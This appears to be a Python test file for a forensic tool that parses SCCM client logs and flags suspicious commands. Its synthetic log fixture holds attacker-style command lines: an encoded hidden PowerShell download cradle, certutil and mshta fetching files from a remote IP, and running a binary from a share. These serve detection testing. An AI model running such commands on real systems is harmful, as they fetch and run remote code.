"""Configuration Manager (SCCM / MECM) client logs. Logs here are SYNTHETIC (made-up hosts, packages and command lines in the CMTrace layout; attack
command lines are the public shapes of SCCM-abuse write-ups, never run). A real-sample check runs when ARGUS_SCCM_SAMPLE names plaso's
test_data/sccm_various.log (downloaded in CI with a pinned sha256, never committed); it is compared with the count and values plaso's own test asserts.
plaso turns the bias after the time into a UTC offset; ARGUS keeps it as written and derives no UTC time, so the comparison is on local time and bias."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine import rule_catalog as RC  # noqa: E402
from argus_core.engine import sccm_rules as R  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import sccm as P  # noqa: E402
from argus_core.engine.forensics import SUM_OUT  # noqa: E402
from argus_core.engine.results import validate_result  # noqa: E402
from argus_core.engine.schema import validate_instance  # noqa: E402


def rec(msg, comp="AppEnforce", t="10:00:00.123+300", d="3-3-2026", typ="1", thread="4242"):
    return f'<![LOG[{msg}]LOG]!><time="{t}" date="{d}" component="{comp}" context="" type="{typ}" thread="{thread}" file="appprovider.cpp:1">\n'


LOG = (rec('+++ Starting Install enforcement for App DT "Updater 7" ApplicationDeliveryType - ScopeId_X/DeploymentType_Y, Revision - 3')
       + rec('    Prepared command line: "C:\\Windows\\ccmcache\\a\\setup.exe" /S')
       + rec('    Prepared command line: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA')
       + rec('    Executing Command line: "\\\\10.9.9.9\\share\\update.exe" with system context')
       + rec('Raising event:\ninstance of SoftDistProgramStartedEvent\n{\n    CommandLine = "cmd.exe /c certutil -urlcache -f http://203.0.113.5/a.exe a.exe";\n};', comp="execmgr")
       + rec("Policy evaluation failed, hr=0x80004005", comp="PolicyAgent", typ="3")
       + rec("Local time only", t="11:00:00.5", comp="CcmExec"))


def run(text):
    a = R.parse_bytes(text.encode("utf-8"))
    return a, R.run_sccm_result("ev", "0" * 64, a, False)


def findings(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_detect(self):
        self.assertEqual(classify_head(LOG.encode(), len(LOG))["evidence_type"], "windows_sccm_log")
        u16 = LOG.encode("utf-16")
        self.assertEqual(classify_head(u16[:4096], len(u16))["evidence_type"], "windows_sccm_log")
        for t in (b"<html><![LOG[x]LOG]!>", b"just text <![LOG[x]LOG]!><time=\"1\"", b'<![LOG[x]LOG]!><time="10:00:00.1" date="bad" component="a">'):
            self.assertNotEqual(classify_head(t, len(t))["evidence_type"], "windows_sccm_log", t)

    def test_fields(self):
        k = P.parse(LOG)
        rs = k["records"]
        self.assertEqual((len(rs), k["unmatched_records"]), (7, 0))
        self.assertEqual((rs[0]["line"], rs[0]["time_local"], rs[0]["bias_minutes"], rs[0]["component"], rs[0]["type"], rs[0]["thread"]),
                         (1, "2026-03-03T10:00:00.123", 300, "AppEnforce", "info", 4242))
        self.assertEqual((rs[4]["line"], rs[4]["component"]), (5, "execmgr"))
        self.assertEqual((rs[5]["line"], rs[5]["type"]), (10, "error"))                   # after the five-line message
        self.assertEqual((rs[6]["time_local"], rs[6]["bias_minutes"]), ("2026-03-03T11:00:00.5", None))
        self.assertEqual(R.commands(rs[4]["message"]), ["cmd.exe /c certutil -urlcache -f http://203.0.113.5/a.exe a.exe"])


class Rules(unittest.TestCase):
    def test_rules(self):
        a, r = run(LOG)
        self.assertEqual(findings(r), [("sccm_command_from_share", "medium"), ("sccm_suspicious_command", "medium"), ("sccm_suspicious_command", "medium")])
        s = [i for i in r.items if i.kind == "finding" and i.data["rule"] == "sccm_suspicious_command"]
        self.assertEqual(sorted(tuple(i.data["classes"]) for i in s), [("download",), ("encoded_command",)])
        self.assertEqual([i.basis[0].locator for i in s], ["line 3", "line 5"])
        self.assertTrue(all(RC.lookup(i.data["rule"]) for i in r.items if i.kind == "finding"))
        self.assertEqual(r.timeline, [])                                              # local time, bias kept as written: no UTC timeline
        self.assertEqual(sum(1 for i in r.items if i.kind == "observation" and i.data.get("artifact") == "sccm_app_enforcement"), 1)
        self.assertEqual(a["digest"]["by_type"], {"info": 6, "error": 1})
        self.assertEqual(validate_instance(dict(SUM_OUT), r.output), [])               # the agent capability's output contract
        self.assertEqual(validate_result(r, allowed_evidence=frozenset({"ev"}))["status"], "ok")

    def test_proxy_execution(self):
        a, r = run(rec('    Prepared command line: mshta.exe http://203.0.113.5/x.hta'))
        self.assertEqual(findings(r), [("sccm_suspicious_command", "high")])

    def test_ordinary_is_quiet(self):
        a, r = run(rec('    Prepared command line: "C:\\Windows\\ccmcache\\b\\msiexec.exe" /i "app.msi" /qn') + rec("Evaluating health check rule", comp="CcmEval"))
        self.assertEqual(findings(r), [])


class Adversarial(unittest.TestCase):
    def test_noise_and_bounds(self):
        t = "<![LOG[no attributes]LOG]!>garbage\n" + LOG + rec("x" * 20000) + "<![LOG[never closed"
        k = P.parse(t)
        self.assertGreaterEqual(k["unmatched_records"], 2)
        self.assertEqual(len(k["records"]), 8)
        a, r = run(t)
        self.assertTrue(all(len(e["message"]) <= 403 for e in a["entries"]))

    def test_secrets_redacted(self):
        a, r = run(rec('    Prepared command line: net use \\\\fs\\x /user:corp\\svc --password=Hunter2Secret'))
        self.assertNotIn("Hunter2Secret", repr(a["digest"]))


class LongValues(unittest.TestCase):
    def test_long_command_line_gives_a_valid_result(self):
        cmd = "powershell.exe -nop -w hidden -enc " + "QQBBAEEA" * 200
        _a, r = run(rec("    Prepared command line: " + cmd) + rec('    Executing Command line: "\\\\fs\\share\\' + "d" * 500 + '.exe"', comp="x" * 120))
        self.assertTrue(all(len(i.title) <= 300 for i in r.items))
        self.assertEqual(sorted(i.data["rule"] for i in r.items if i.kind == "finding"), ["sccm_command_from_share", "sccm_suspicious_command"])
        validate_result(r, allowed_evidence=frozenset({"ev"}))


class Reference(unittest.TestCase):
    def test_plaso_sample(self):
        p = os.environ.get("ARGUS_SCCM_SAMPLE")
        if not p:
            self.skipTest("ARGUS_SCCM_SAMPLE not set")
        data = Path(p).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), "f5ae31fa0167a6a5f1a7b12da20e632853e242af65576a4197e4d75683bf9196")
        self.assertEqual(classify_head(data[:2048], len(data))["evidence_type"], "windows_sccm_log")
        k = P.parse(P.text_of(data))
        rs = k["records"]
        self.assertEqual((len(rs), k["unmatched_records"]), (10, 0))                  # plaso: 10 event_data
        self.assertEqual((rs[0]["component"], rs[0]["time_local"], rs[0]["bias_minutes"]), ("AppEnforce", "2014-11-28T19:33:19.766", -330))   # plaso event 0 (19:33:19.766, bias -330)
        self.assertEqual((rs[3]["component"], rs[3]["time_local"], rs[3]["bias_minutes"]), ("SCClient", "2015-01-02T10:22:50.8734966", None))  # plaso event 3
        self.assertTrue(rs[0]["message"].startswith('+++ Starting Install enforcement for App DT "Application Foo Version 2.2"'))
        a = R.artifact(k)
        r = R.run_sccm_result("ev", "0" * 64, a, False)
        self.assertEqual(findings(r), [])


if __name__ == "__main__":
    unittest.main()
